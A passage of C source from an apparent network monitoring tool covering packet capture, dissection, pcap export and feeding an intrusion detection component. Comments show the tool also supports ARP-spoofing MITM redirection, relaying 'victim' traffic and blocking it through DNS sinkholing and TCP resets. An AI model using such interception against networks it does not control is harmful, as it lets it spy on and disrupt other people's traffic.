    pkt.raw_len = raw_len;

    passive_discovery_observe_frame(
        datalink_type == DLT_LINUX_SLL ? PD_DLT_LINUX_SLL :
        (datalink_type == DLT_LINUX_SLL2 ? PD_DLT_LINUX_SLL2 : PD_DLT_EN10MB),
        data, caplen, ts);

    if (datalink_type == DLT_LINUX_SLL)
        dissect_linux_sll(&pkt, data, caplen);
    else if (datalink_type == DLT_LINUX_SLL2)
        dissect_linux_sll2(&pkt, data, caplen);
    else if (datalink_type == DLT_RAW || datalink_type == DLT_IPV4 || datalink_type == DLT_IPV6)
        dissect_raw_ip(&pkt, data, caplen);
    else
        dissect_ethernet(&pkt, data, caplen);
    if (pkt.protocol[0] == '\0') {
        strncpy(pkt.protocol, "ETH", sizeof(pkt.protocol) - 1);
        strncpy(pkt.info, "Ethernet frame", sizeof(pkt.info) - 1);
    }

    platform_mutex_lock(&global_lock);
    if (pkt_buf_ensure_locked() == 0) {
        pkt.packet_number = total_captured + 1;
        packet_record_copy(&packet_buffer[write_idx], &pkt);
        write_idx = (write_idx + 1) % g_pkt_buf_cap;
        total_captured++;
        if (packet_count < g_pkt_buf_cap) packet_count++;
        stats.total = total_captured;
    }
    platform_mutex_unlock(&global_lock);

    if (out) packet_record_copy(out, &pkt);
    return 1;
}

/* ==================================================================
 *   CORE API
 * ================================================================== */

void full_monitor_set_ring_capacity(int cap) {
    if (cap < PACKET_BUFFER_MIN_CAP) cap = PACKET_BUFFER_MIN_CAP;
    if (cap > PACKET_BUFFER_MAX_CAP) cap = PACKET_BUFFER_MAX_CAP;
    if (!initialized) {
        g_pkt_buf_cap = cap;
        return;
    }
    platform_mutex_lock(&global_lock);
    PacketRecord *nb = (PacketRecord *)calloc((size_t)cap, sizeof(PacketRecord));
    if (nb) {
        free(packet_buffer);
        packet_buffer = nb;
        g_pkt_buf_cap = cap;
        write_idx = 0;
        packet_count = 0;
    }
    platform_mutex_unlock(&global_lock);
}

int full_monitor_get_ring_capacity(void) {
    return g_pkt_buf_cap;
}

int full_monitor_set_bpf(const char *expr, char *err, size_t err_sz) {
    if (err && err_sz) err[0] = '\0';
    const char *e = (expr && expr[0]) ? expr : "";
    if (e[0]) {
        int export_dlt = atomic_load(&g_datalink_type);
    if (export_dlt <= 0) export_dlt = DLT_EN10MB;
    pcap_t *dead = pcap_open_dead(export_dlt, 65535);
        if (dead) {
            struct bpf_program prog;
            int rc = pcap_compile(dead, &prog, e, 1, PCAP_NETMASK_UNKNOWN);
            if (rc != 0) {
                if (err && err_sz) snprintf(err, err_sz, "%s", pcap_geterr(dead));
                pcap_close(dead);
                return -1;
            }
            pcap_freecode(&prog);
            pcap_close(dead);
        }
    }
    if (initialized) platform_mutex_lock(&global_lock);
    snprintf(g_bpf_expr, sizeof(g_bpf_expr), "%s", e);
    g_bpf_dirty = 1;
    if (initialized) platform_mutex_unlock(&global_lock);
    return 0;
}

void full_monitor_get_bpf(char *out, size_t sz) {
    if (!out || sz == 0) return;
    if (initialized) platform_mutex_lock(&global_lock);
    snprintf(out, sz, "%s", g_bpf_expr);
    if (initialized) platform_mutex_unlock(&global_lock);
}

int siphon_export_pcap(const char *path, const PacketRecord *pkts, int count,
                       char *err, size_t err_sz) {
    if (err && err_sz) err[0] = '\0';
    if (!path || !path[0]) {
        if (err && err_sz) snprintf(err, err_sz, "output path is empty");
        return -1;
    }
    if (!pkts || count <= 0) {
        if (err && err_sz) snprintf(err, err_sz, "no packets to export");
        return -1;
    }
    int export_dlt = atomic_load(&g_datalink_type);
    if (export_dlt <= 0) export_dlt = DLT_EN10MB;
    pcap_t *dead = pcap_open_dead(export_dlt, 65535);
    if (!dead) {
        if (err && err_sz) snprintf(err, err_sz, "pcap_open_dead failed");
        return -1;
    }
    pcap_dumper_t *dumper = pcap_dump_open(dead, path);
    if (!dumper) {
        if (err && err_sz) snprintf(err, err_sz, "%s", pcap_geterr(dead));
        pcap_close(dead);
        return -1;
    }
    int written = 0;
    for (int i = 0; i < count; i++) {
        if (pkts[i].raw_len <= 0) continue;
        struct pcap_pkthdr hdr;
        double ts = pkts[i].timestamp > 0.0 ? pkts[i].timestamp : (double)time(NULL);
        hdr.ts.tv_sec  = (time_t)ts;
        hdr.ts.tv_usec = (suseconds_t)((ts - (double)hdr.ts.tv_sec) * 1000000.0);
        if (hdr.ts.tv_usec < 0) hdr.ts.tv_usec = 0;
        hdr.caplen = (bpf_u_int32)pkts[i].raw_len;
        hdr.len    = (bpf_u_int32)(pkts[i].length > pkts[i].raw_len ? pkts[i].length : pkts[i].raw_len);
        pcap_dump((u_char *)dumper, &hdr, pkts[i].raw_data);
        written++;
    }
    pcap_dump_flush(dumper);
    pcap_dump_close(dumper);
    pcap_close(dead);
    return written;
}

void full_monitor_init(void) {
    if (initialized) return;
    passive_discovery_init();
    arbiter_init();
    platform_mutex_init(&global_lock);
    pkt_buf_ensure_locked();
    if (packet_buffer)
        memset(packet_buffer, 0, (size_t)g_pkt_buf_cap * sizeof(PacketRecord));
    memset(&stats, 0, sizeof(stats));
    write_idx = 0;
    packet_count = 0;
    total_captured = 0;
    if (!g_dump_lock_init) {
        platform_mutex_init(&g_dump_lock);
        g_dump_lock_init = 1;
    }
    initialized = 1;
}

void full_monitor_cleanup(void) {
    if (!initialized) return;
    running = 0;
    monitor_break_loop();
    pthread_mutex_lock(&g_mon_thr_lock);
    int join_it = g_monitor_thread_joinable;
    platform_thread_t mt = g_monitor_thread;
    g_monitor_thread_joinable = 0;
    pthread_mutex_unlock(&g_mon_thr_lock);
    if (join_it) platform_thread_join(mt);
    flight_rec_cleanup();
    arbiter_cleanup();
    full_monitor_pcap_record_stop();
    platform_mutex_lock(&global_lock);
    if (g_view_bpf_active) {
        pcap_freecode(&g_view_bpf);
        g_view_bpf_active = 0;
        g_view_bpf_dlt = -1;
    }
    free(packet_buffer);
    packet_buffer = NULL;
    packet_count = 0;
    write_idx = 0;
    platform_mutex_unlock(&global_lock);
    platform_mutex_destroy(&global_lock);
    initialized = 0;
}

/* A recording is open in SIPHON: live packets must not push it out of the buffer or mix
 * with it. WARDEN, ATLAS and the recorders still get every packet. Under global_lock. */
static int g_live_held = 0;

/* Ana packet handler — her paket için 1 kere çağrılır.
 * forged: the frame came in from the network although it carries our own source MAC. libpcap hands
 * out the same frame once more, without saying so, and there it counts as ours. */
/* First part: takes the packet apart. Needs nothing but the packet, any thread may do it. */
static void packet_read(PacketRecord *rec, const struct pcap_pkthdr *header, const u_char *packet) {
    packet_record_clear(rec);

    /* Timestamp */
    rec->timestamp = (double)header->ts.tv_sec + (header->ts.tv_usec / 1000000.0);
    rec->length = header->len;

    /* Raw data copy */
    int raw_len = ((int)header->caplen < MAX_RAW_SIZE) ? (int)header->caplen : MAX_RAW_SIZE;
    memcpy(rec->raw_data, packet, raw_len);
    rec->raw_len = raw_len;

    /* Başla: datalink tipine göre dissect (SADECE 1 kere!) */
    if (g_datalink_type == DLT_LINUX_SLL) {
        dissect_linux_sll(rec, packet, header->caplen);
    } else if (g_datalink_type == DLT_LINUX_SLL2) {
        dissect_linux_sll2(rec, packet, header->caplen);
    } else if (g_datalink_type == DLT_RAW || g_datalink_type == DLT_IPV4 || g_datalink_type == DLT_IPV6) {
        dissect_raw_ip(rec, packet, header->caplen);
    } else {
        dissect_ethernet(rec, packet, header->caplen);
    }
}

/* Second part: what it means, together with all packets before it. One thread, in order. */
static void packet_judge(PacketRecord *rec, const struct pcap_pkthdr *header, const u_char *packet, int forged, const IdsPrepared *ahead) {
    rec->packet_number = total_captured + 1;  /* yaklaşık, lock öncesi */

    /* Pasif coklu protokol kesfi: ham kare (VLAN ve SLL2 dahil) passive_discovery'e */
    int own_src = !forged && own_src_mac(rec);      /* Kendi karelerimizi ayirt et (kaynak MAC = bizim MAC). */
    /* Not what we send ourselves: while we redirect, we say that the router is here, and pass on
     * the traffic of others. Believing that put our own address next to the router and the devices. */
    if (!forged && !own_src) passive_discovery_observe_frame(
        g_datalink_type == DLT_LINUX_SLL ? PD_DLT_LINUX_SLL :
        (g_datalink_type == DLT_LINUX_SLL2 ? PD_DLT_LINUX_SLL2 : PD_DLT_EN10MB),
        packet, (int)header->caplen, rec->timestamp);

    /* IDS besleme: Ethernet, SLL, SLL2 ("any"), ve RAW IP (VPN/TUN) datalink'lerinin tamami desteklenir. */
    int own_local_out = own_src && is_own_local_ip(rec->src_ip);

    /* Push frame into Flight Recorder ring BEFORE WARDEN evaluates it so the
     * exact triggering packet is always included in the sealed evidence PCAP. */
    if (!own_src || own_local_out) {
        flight_rec_push(packet, (int)header->caplen, (int)header->len,
                        rec->timestamp, g_datalink_type);
    }

    if ((g_datalink_type == DLT_EN10MB || g_datalink_type == DLT_LINUX_SLL ||
         g_datalink_type == DLT_LINUX_SLL2 || g_datalink_type == DLT_RAW ||
         g_datalink_type == DLT_IPV4 || g_datalink_type == DLT_IPV6) &&
        (!own_src || own_local_out)) {
        if (ahead) ids_process_prepared(ahead, rec, forged);
        else if (forged) ids_process_forged_dlt(g_datalink_type, rec, packet, (int)header->caplen);
        else ids_process_packet_dlt(g_datalink_type, rec, packet, (int)header->caplen);
        if (!forged) atlas_ingest_packet(rec);
    }

    /* Userspace SIPHON view/record BPF check (never blocks WARDEN/FlightRec/ATLAS/ARBITER!) */
    int view_match = 1;
    platform_mutex_lock(&global_lock);
    if (g_view_bpf_active && g_view_bpf_dlt == g_datalink_type) {
        view_match = pcap_offline_filter(&g_view_bpf, header, packet) != 0;
    }
    platform_mutex_unlock(&global_lock);

    /* Record both external frames and our own local TX (excluding MITM relay duplicates). */
    if ((!own_src || own_local_out) && view_match)
        pcap_dump_record(header, packet);

    /* SPAN/mirror algilama + cihaz aktivitesi + ARP spoof watchdog yalnizca
     * bize AIT OLMAYAN kareler icin: MITM ile ilerlettigimiz TX kopyalari
     * burada ikinci kez sayilmaz. */
    if (forged) {
        /* Looked at, recorded and shown. It must not steer anything. */
    } else if (!own_src) {
        g_last_foreign_ts = (long long)header->ts.tv_sec;
        mirror_note_frame(rec);
        act_note(rec);
        arp_spoof_note_seen(rec);   /* iceride calisma durumu kontrol edilir */
        /* Arbiter: kurban (bize ait olmayan) trafigini gozle ve kural
         * varsa DNS sinkhole / TCP RST ile uygula. */
        arbiter_observe(rec);
    } else if (own_local_out) {
        /* Tek-makine senaryosu: kendi cikis trafigimiz (kaynak IP = kendi IP,
         * or. Firefox DNS sorgusu / TLS ClientHello SNI). Kurban = kendi IP
         * oldugu icin gozlem kaydedilir ve bloklama yerel (loopback) teslimle
         * uygulanir. */
        arbiter_observe(rec);
    }

    /* Eğer protokol hâlâ boşsa varsayılan ata */
    if (rec->protocol[0] == '\0') {
        strncpy(rec->protocol, "ETH", sizeof(rec->protocol) - 1);
        strncpy(rec->info, "Ethernet frame", sizeof(rec->info) - 1);
    }

    /* MITM relay kopyalari (kaynak MAC bizim ama kaynak IP kurban) GUI
     * ring'ine girmez. View BPF filtresi eslesmiyorsa yalnizca SIPHON ring'i atlanir. */
    if ((own_src && !own_local_out) || !view_match) return;

    /* Buffer'a ekle (thread-safe) */
    platform_mutex_lock(&global_lock);
    if (!g_live_held && pkt_buf_ensure_locked() == 0) {
        packet_record_copy(&packet_buffer[write_idx], rec);
        write_idx = (write_idx + 1) % g_pkt_buf_cap;
        total_captured++;
        if (packet_count < g_pkt_buf_cap) packet_count++;
        stats.total = total_captured;
    }
    platform_mutex_unlock(&global_lock);
}

static void handle_packet(const struct pcap_pkthdr *header, const u_char *packet, int forged) {
    PacketRecord rec;
    packet_read(&rec, header, packet);
    packet_judge(&rec, header, packet, forged, NULL);
}

/* ---- The same by several threads, once one of them is not enough (capture_lanes.h) ---- */
typedef struct {
    struct pcap_pkthdr h;
    u_char            *frame;
    u_int              cap;
    int                forged;
    PacketRecord       rec;
    IdsPrepared       *ahead;
} LaneSlot;

static void lane_free(void *p) {
    LaneSlot *s = p;
    free(s->frame);
    ids_prepared_free(s->ahead);
    free(s);
}

static void *lane_new(void) {
    LaneSlot *s = malloc(sizeof(*s));
    if (!s) return NULL;
    s->cap = 2048;
    s->frame = malloc(s->cap);
    s->ahead = ids_prepared_new();
    if (!s->frame || !s->ahead) { lane_free(s); return NULL; }
    return s;
}

static void lane_work(void *p) {
    LaneSlot *s = p;
    packet_read(&s->rec, &s->h, s->frame);
    ids_prepare(s->ahead);
}

static void lane_judge(void *p) {
    LaneSlot *s = p;
    packet_judge(&s->rec, &s->h, s->frame, s->forged, s->ahead);
}

/* ---- More cards than one (networks.h) ----
 * One thread listens on all of them: it only hands packets on, and their order stays one order. */
typedef struct {
    char               name[MAX_IFACE_LEN];
    pcap_t            *h;
    int                fd;
    unsigned           index;
    unsigned char      mac[6];
    int                mac_ok;
    time_t             next_try, checked;
} MoreCard;
static MoreCard        g_more[MORE_CARDS];           /* capture thread only */
static int             g_more_n;
static pthread_mutex_t g_more_lock = PTHREAD_MUTEX_INITIALIZER;
static char            g_more_want[MORE_CARDS][MAX_IFACE_LEN];     /* under g_more_lock, as the next ones */
static int             g_more_want_n;
static _Atomic int     g_more_changed;
static CardHealth      g_more_health[MORE_CARDS];
static int             g_card;                       /* whose packet it is */
static int             g_card_main;                  /* the number of the main card: 0, or MORE_CARDS + 1 */

void full_monitor_set_more_cards(const char (*names)[MAX_IFACE_LEN], int n) {
    if (n > MORE_CARDS) n = MORE_CARDS;
    pthread_mutex_lock(&g_more_lock);
    int same = n == g_more_want_n;
    for (int i = 0; i < n && same; i++) same = !strcmp(g_more_want[i], names[i]);
    if (!same) {
        for (int i = 0; i < n; i++) snprintf(g_more_want[i], sizeof(g_more_want[i]), "%s", names[i]);
        g_more_want_n = n;
        g_more_changed = 1;
    }
    pthread_mutex_unlock(&g_more_lock);
}

int full_monitor_get_more_cards(CardHealth *out, int max) {
    pthread_mutex_lock(&g_more_lock);
    const int n = g_more_want_n < max ? g_more_want_n : max;
    for (int i = 0; i < n; i++) {
        if (!running) { memset(&out[i], 0, sizeof(out[i])); snprintf(out[i].iface, sizeof(out[i].iface), "%s", g_more_want[i]); }
        else out[i] = g_more_health[i];
    }
    pthread_mutex_unlock(&g_more_lock);
    return n;
}

static void more_say(int i, int state, const char *error) {
    pthread_mutex_lock(&g_more_lock);
    CardHealth *c = &g_more_health[i];
    snprintf(c->iface, sizeof(c->iface), "%s", g_more[i].name);
    if (c->state != state || strcmp(c->error, error))
        fprintf(stderr, "[FULL_MONITOR] Additional card %s: %s\n", g_more[i].name, state == CAPTURE_OK ? "listening" : error);
    c->state = state;
    snprintf(c->error, sizeof(c->error), "%s", error);
    pthread_mutex_unlock(&g_more_lock);
}

/* The same packet may come in on two cards: a broadcast, or two mirror ports of one path. It is one
 * packet. Told apart from a repetition by the card and by the time; tags of VLANs do not count. */
#define TWICE_SLOTS 65536
#define TWICE_SEC   0.05
static struct { uint64_t what; double at; int card; } *g_twice;
static int packet_twice(const struct pcap_pkthdr *h, const u_char *p) {
    if (!g_twice || h->caplen < 34) return 0;
    u_int at = 12;
    while (at + 4 < h->caplen && at < 20 && ((p[at] == 0x81 && !p[at + 1]) || (p[at] == 0x88 && p[at + 1] == 0xA8))) at += 4;
    uint64_t v = 1469598103934665603ull ^ (h->len - at);
    for (u_int i = 0; i < 12; i++) v = (v ^ p[i]) * 1099511628211ull;
    /* Type, both headers with their checksums, a little of the contents. */
    for (u_int i = at, end = at + 80 < h->caplen ? at + 80 : h->caplen; i < end; i++) v = (v ^ p[i]) * 1099511628211ull;
    const double now = (double)h->ts.tv_sec + h->ts.tv_usec / 1e6;
    /* Four places for each, the oldest makes room. */
    const unsigned s = (unsigned)(v >> 20) % (TWICE_SLOTS / 4) * 4;
    unsigned old = s;
    for (unsigned k = s; k < s + 4; k++) {
        if (g_twice[k].what == v && g_twice[k].card != g_card && now - g_twice[k].at < TWICE_SEC && g_twice[k].at - now < TWICE_SEC) return 1;
        if (g_twice[k].at < g_twice[old].at) old = k;
    }
    g_twice[old].what = v;
    g_twice[old].at = now;
    g_twice[old].card = g_card;
    return 0;
}

static CaptureLanes *g_lanes;        /* capture thread only */
static int           g_lanes_on;     /* this packet and the next ones go to the lanes */

static void packet_arrived(const struct pcap_pkthdr *header, const u_char *packet, int forged) {
    if (!forged && packet_twice(header, packet)) return;
    LaneSlot *s = g_lanes_on ? lanes_next(g_lanes) : NULL;
    if (s && s->cap < header->caplen) {
        u_char *b = realloc(s->frame, header->caplen);
        if (b) { s->frame = b; s->cap = header->caplen; } else s = NULL;
    }
    if (!s) {
        if (g_lanes_on) lanes_drain(g_lanes);       /* no memory: this one waits for its turn */
        handle_packet(header, packet, forged);
        return;
    }
    s->h = *header;
    s->forged = forged;
    memcpy(s->frame, packet, header->caplen);
    ids_intake(s->ahead, g_datalink_type, &s->rec, s->frame, (int)header->caplen, forged);
    lanes_push(g_lanes);
}

static void lanes_start(void) {
    static const LaneOps ops = {lane_new, lane_free, lane_work, lane_judge};
    g_lanes_on = 0;
    g_lanes = lanes_open(lanes_default_workers(), &ops);
}

static void lanes_end(void) {
    lanes_close(g_lanes);
    g_lanes = NULL;
    g_lanes_on = 0;
}

/* A quiet network needs one thread. When packets wait, all take part; `took`: how many the last
 * look brought, of at most CAPTURE_LOOK. */
#define CAPTURE_LOOK 100
static void lanes_steer(int took) {
    if (!g_lanes) return;
    if (g_lanes_on) {
        lanes_send(g_lanes);
        if (took < CAPTURE_LOOK && !lanes_busy(g_lanes)) g_lanes_on = 0;
    } else if (took >= CAPTURE_LOOK) {
        g_lanes_on = 1;
        pthread_mutex_lock(&g_health_lock);
        g_health.rushes++;
        pthread_mutex_unlock(&g_health_lock);
    }
}

static void pcap_cb(u_char *user, const struct pcap_pkthdr *h, const u_char *pkt) {
    (void)user;
    packet_arrived(h, pkt, 0);
}

/* Every packet at once, or many of them? In immediate mode the kernel keeps 64 KB for each packet,
 * so the buffer is full after a few hundred, and a rush is lost. Otherwise it packs them one behind
 * the other: tens of thousands fit, but they come up to 5 ms late. Only who has to answer faster
 * than a server does (blocked sites, redirection) needs them at once. */
#define CAPTURE_BUFFER (32 * 1024 * 1024)
static int g_at_once;      /* how the main card is open; capture thread only */
static int capture_must_react(void) { return arbiter_rule_count() > 0 || arp_spoof_is_running(); }

static pcap_t *siphon_open_pcap_tuned(const char *name, int at_once, char *errbuf) {
    pcap_t *h = pcap_create(name, errbuf);
    if (!h) return pcap_open_live(name, 65535, 1, 100, errbuf);
    (void)pcap_set_snaplen(h, 65535);
    (void)pcap_set_promisc(h, 1);
    (void)pcap_set_timeout(h, 5);
    (void)pcap_set_buffer_size(h, CAPTURE_BUFFER);
    (void)pcap_set_immediate_mode(h, at_once);
    int rc = pcap_activate(h);
    if (rc < 0) {
        snprintf(errbuf, PCAP_ERRBUF_SIZE, "%s", pcap_geterr(h));
        pcap_close(h);
        return pcap_open_live(name, 65535, 1, 100, errbuf);
    }
    return h;
}

/* Try to open an interface, only accept Ethernet (DLT_EN10MB) datalink */
static pcap_t *try_open_ethernet(const char *name, char *errbuf) {
    /* libpcap also lists the message buses of the desktop, bluetooth and USB. Only opening a bus
     * makes us an observer of it, and libpcap keeps that connection after pcap_close(): the bus
     * fills up and other programs, a browser for one, wait for it. */
    if (if_nametoindex(name) == 0) return NULL;
    pcap_t *h = siphon_open_pcap_tuned(name, g_at_once = capture_must_react(), errbuf);
    if (!h) return NULL;
    int dlt = pcap_datalink(h);
    if (dlt != DLT_EN10MB) {
        /* Not Ethernet — close and skip */
        fprintf(stderr, "[FULL_MONITOR] Skipping %s (datalink=%d, need Ethernet)\n", name, dlt);
        pcap_close(h);
        return NULL;
    }
    fprintf(stderr, "[FULL_MONITOR] Opened %s (Ethernet)\n", name);
    strncpy(g_capture_opened_iface, name, sizeof(g_capture_opened_iface) - 1);
    return h;
}

/* ==========================================================================
 *   /proc/net FALLBACK — When pcap can't open real interfaces (no CAP_NET_RAW)
 *   Polls /proc/net/tcp, /proc/net/udp, /proc/net/tcp6, /proc/net/udp6
 *   to build PacketRecords from active connections.
 * ========================================================================== */

static void hex_to_ip(const char *hex, char *ip, int ip_len) {
    unsigned int addr;
    sscanf(hex, "%x", &addr);
    unsigned char *b = (unsigned char *)&addr;
    snprintf(ip, ip_len, "%d.%d.%d.%d", b[0], b[1], b[2], b[3]);
}

/* /proc/net/tcp6 ve /proc/net/udp6: adresler 4 adet little-endian u32 olarak
 * %08X biciminde yazilir (ornek ::1 -> son kelime 01000000). Her kelimeyi
 * byte dizisine cevirip inet_ntop ile metne donusturuyoruz. */
static int hex_to_ip6(const char *hex, char *ip, int ip_len) {
    unsigned int w[4];
    if (sscanf(hex, "%8x%8x%8x%8x", &w[0], &w[1], &w[2], &w[3]) != 4) return -1;
    struct in6_addr a;
    memset(&a, 0, sizeof(a));
    for (int i = 0; i < 4; i++) {
        a.s6_addr[i * 4 + 0] = (unsigned char)(w[i] & 0xFF);
        a.s6_addr[i * 4 + 1] = (unsigned char)((w[i] >> 8) & 0xFF);
        a.s6_addr[i * 4 + 2] = (unsigned char)((w[i] >> 16) & 0xFF);
        a.s6_addr[i * 4 + 3] = (unsigned char)((w[i] >> 24) & 0xFF);
    }
    return inet_ntop(AF_INET6, &a, ip, ip_len) ? 0 : -1;
}

/* 32 hex hanelik (128 bit) adres alani tamamen sifir mi? */
static int all_zero_hex(const char *hex) {
    for (int i = 0; hex[i]; i++)
        if (hex[i] != '0') return 0;
    return 1;
}

/* TCP state names */
static const char *tcp_state_name(int state) {
    switch (state) {
        case 1:  return "ESTABLISHED";
        case 2:  return "SYN_SENT";
        case 3:  return "SYN_RECV";
        case 4:  return "FIN_WAIT1";
        case 5:  return "FIN_WAIT2";
        case 6:  return "TIME_WAIT";
        case 7:  return "CLOSE";
        case 8:  return "CLOSE_WAIT";
        case 9:  return "LAST_ACK";
        case 10: return "LISTEN";
        case 11: return "CLOSING";
        default: return "UNKNOWN";
    }
}

/* Parse one line from /proc/net/tcp or /proc/net/udp and create a PacketRecord */
static int parse_proc_net_line(const char *line, const char *proto, PacketRecord *pkt) {
    unsigned int sl;
    char local_hex_addr[40], remote_hex_addr[40];
    unsigned int local_port, remote_port;
    unsigned int state;
    unsigned int tx_queue, rx_queue;
    unsigned int timer, tm_when;
    unsigned int uid;

    int parsed = sscanf(line, " %u: %32[0-9A-Fa-f]:%X %32[0-9A-Fa-f]:%X %X %X:%X %X:%X %*X %u",
                        &sl, local_hex_addr, &local_port,
                        remote_hex_addr, &remote_port,
                        &state, &tx_queue, &rx_queue,
                        &timer, &tm_when, &uid);
    if (parsed < 11) return 0;

    /* tcp6/udp6 satirlarinda adresler 32 hex hanedir; v4 ise 8 hane */
    int is_v6 = (strlen(local_hex_addr) == 32);
    int is_tcp = (strcmp(proto, "TCP") == 0);

    /* UDP saf dinleyiciler (uzak 0.0.0.0:0 / ::0:0) trafik sayilmaz */
    if (!is_tcp && all_zero_hex(remote_hex_addr) && remote_port == 0) return 0;

    memset(pkt, 0, sizeof(PacketRecord));
    pkt->timestamp = (double)time(NULL);
    
    if (is_v6) {
        hex_to_ip6(local_hex_addr, pkt->src_ip, sizeof(pkt->src_ip));
        hex_to_ip6(remote_hex_addr, pkt->dst_ip, sizeof(pkt->dst_ip));
    } else {
        hex_to_ip(local_hex_addr, pkt->src_ip, sizeof(pkt->src_ip));
        hex_to_ip(remote_hex_addr, pkt->dst_ip, sizeof(pkt->dst_ip));
    }
    snprintf(pkt->src_port, sizeof(pkt->src_port), "%d", local_port);
    snprintf(pkt->dst_port, sizeof(pkt->dst_port), "%d", remote_port);
    strncpy(pkt->protocol, proto, sizeof(pkt->protocol) - 1);

    if (is_tcp) {
        const char *sname = tcp_state_name(state);
        snprintf(pkt->info, sizeof(pkt->info), "%d → %d [%s] tx=%u rx=%u",
                 local_port, remote_port, sname, tx_queue, rx_queue);
        strncpy(pkt->flags, sname, sizeof(pkt->flags) - 1);

        /* Upgrade protocol for well-known ports */
        if (local_port == 443 || remote_port == 443 ||
            local_port == 8443 || remote_port == 8443)
            strncpy(pkt->protocol, "TLS", sizeof(pkt->protocol) - 1);
        else if (local_port == 80 || remote_port == 80 ||
                 local_port == 8080 || remote_port == 8080)
            strncpy(pkt->protocol, "HTTP", sizeof(pkt->protocol) - 1);
        else if (local_port == 22 || remote_port == 22)
            strncpy(pkt->protocol, "SSH", sizeof(pkt->protocol) - 1);
        else if (local_port == 53 || remote_port == 53)
            strncpy(pkt->protocol, "DNS", sizeof(pkt->protocol) - 1);
        else if (local_port == 21 || remote_port == 21)
            strncpy(pkt->protocol, "FTP", sizeof(pkt->protocol) - 1);
        else if (local_port == 25 || remote_port == 25 ||
                 local_port == 587 || remote_port == 587)
            strncpy(pkt->protocol, "SMTP", sizeof(pkt->protocol) - 1);
        else if (local_port == 3306 || remote_port == 3306)
            strncpy(pkt->protocol, "MySQL", sizeof(pkt->protocol) - 1);
        else if (local_port == 5432 || remote_port == 5432)
            strncpy(pkt->protocol, "PostgreSQL", sizeof(pkt->protocol) - 1);
        else if (local_port == 6379 || remote_port == 6379)
            strncpy(pkt->protocol, "Redis", sizeof(pkt->protocol) - 1);
        else if (local_port == 3389 || remote_port == 3389)
            strncpy(pkt->protocol, "RDP", sizeof(pkt->protocol) - 1);
    } else {
        snprintf(pkt->info, sizeof(pkt->info), "%d → %d Len=?",
                 local_port, remote_port);

        if (local_port == 53 || remote_port == 53)
            strncpy(pkt->protocol, "DNS", sizeof(pkt->protocol) - 1);
        else if (local_port == 67 || remote_port == 67 ||
                 local_port == 68 || remote_port == 68)
            strncpy(pkt->protocol, "DHCP", sizeof(pkt->protocol) - 1);
        else if (local_port == 5353 || remote_port == 5353)
            strncpy(pkt->protocol, "mDNS", sizeof(pkt->protocol) - 1);
        else if (local_port == 123 || remote_port == 123)
            strncpy(pkt->protocol, "NTP", sizeof(pkt->protocol) - 1);
        else if (local_port == 161 || remote_port == 161)
            strncpy(pkt->protocol, "SNMP", sizeof(pkt->protocol) - 1);
        else if (local_port == 443 || remote_port == 443)
            strncpy(pkt->protocol, "QUIC", sizeof(pkt->protocol) - 1);
    }

    /* Add a layer for display */
    add_layer(pkt, is_tcp ? LAYER_TCP : LAYER_UDP,
              is_tcp ? "TCP Connection" : "UDP Connection",
              pkt->info, 0, 0,
              "Source: %s:%d\nDestination: %s:%d\nProtocol: %s\n%s",
              pkt->src_ip, local_port, pkt->dst_ip, remote_port,
              pkt->protocol, is_tcp ? pkt->flags : "");

    /* NOT: /proc/net modunda IDS icin sentetik ham cerceve URETILMEZ.
       Kullanici talebi: sadece gercek paket verisi islenir, uydurma
       kareler uretilip IDS'ye beslenmez. raw_data bu modda bos kalir. */

    return 1;
}

/* Parse /proc/net/tcp or /proc/net/udp and add entries to buffer */
static int poll_proc_net_file(const char *path, const char *proto) {
    FILE *fp = fopen(path, "r");
    if (!fp) return 0;

    char line[512];
    fgets(line, sizeof(line), fp); /* skip header */

    int added = 0;
    while (fgets(line, sizeof(line), fp)) {
        PacketRecord pkt;
        if (parse_proc_net_line(line, proto, &pkt)) {
            pkt.packet_number = total_captured + 1;

            ids_process_packet(&pkt);
            atlas_ingest_packet(&pkt);

            platform_mutex_lock(&global_lock);
            if (!g_live_held && pkt_buf_ensure_locked() == 0) {
                packet_record_copy(&packet_buffer[write_idx], &pkt);
                write_idx = (write_idx + 1) % g_pkt_buf_cap;
                total_captured++;
                if (packet_count < g_pkt_buf_cap) packet_count++;
                stats.total = total_captured;
            }
            if (strcmp(pkt.protocol, "TCP") == 0 ||
                strcmp(pkt.protocol, "TLS") == 0 ||
                strcmp(pkt.protocol, "HTTP") == 0 ||
                strcmp(pkt.protocol, "SSH") == 0 ||
                strcmp(pkt.protocol, "FTP") == 0 ||
                strcmp(pkt.protocol, "SMTP") == 0)
                __sync_fetch_and_add(&stats.tcp, 1);
            else if (strcmp(pkt.protocol, "UDP") == 0 ||
                     strcmp(pkt.protocol, "QUIC") == 0)
                __sync_fetch_and_add(&stats.udp, 1);
            else if (strcmp(pkt.protocol, "DNS") == 0)
                __sync_fetch_and_add(&stats.dns, 1);
            else if (strcmp(pkt.protocol, "DHCP") == 0)
                __sync_fetch_and_add(&stats.dhcp, 1);
            else if (strcmp(pkt.protocol, "mDNS") == 0)
                __sync_fetch_and_add(&stats.mdns, 1);
            platform_mutex_unlock(&global_lock);
            added++;
        }
    }
    fclose(fp);
    return added;
}

/* Fallback thread: polls /proc/net every 2 seconds */
static void *procnet_fallback_thread(void *arg) {
    (void)arg;
    fprintf(stderr, "[FULL_MONITOR] Fallback mode: polling /proc/net (no CAP_NET_RAW for pcap)\n");
    fprintf(stderr, "[FULL_MONITOR] Ipucu: Tum trafigi gormek icin sudo ile calistirin veya:\n");
    fprintf(stderr, "[FULL_MONITOR]   sudo setcap cap_net_raw,cap_net_admin+eip ./build/ashwire\n");

    for (int i = 0; i < 20 && running; i++) platform_sleep_ms(50);   /* ilk başta biraz bekle */

    while (running) {
        /* Clear old entries on each poll to avoid duplicates growing endlessly */
        platform_mutex_lock(&global_lock);
        write_idx = 0;
        packet_count = 0;
        /* Don't reset total_captured — keep cumulative stats */
        platform_mutex_unlock(&global_lock);

        poll_proc_net_file("/proc/net/tcp", "TCP");
        poll_proc_net_file("/proc/net/udp", "UDP");
        poll_proc_net_file("/proc/net/tcp6", "TCP");
        poll_proc_net_file("/proc/net/udp6", "UDP");

        /* Every 2 seconds, in short steps: cleanup and NIC switch wait for this thread. */
        for (int i = 0; i < 40 && running; i++) platform_sleep_ms(50);
    }
    return NULL;
}

/* ---- Frames that came in with our own source MAC ---- */
static OwnFrames g_own_frames;      /* only the capture thread uses it */
static int       g_own_fd = -1;

static int own_ip_bin(int family, const uint8_t *addr) {
    size_t sz = family == AF_INET ? 4 : 16;
    int hit = 0;
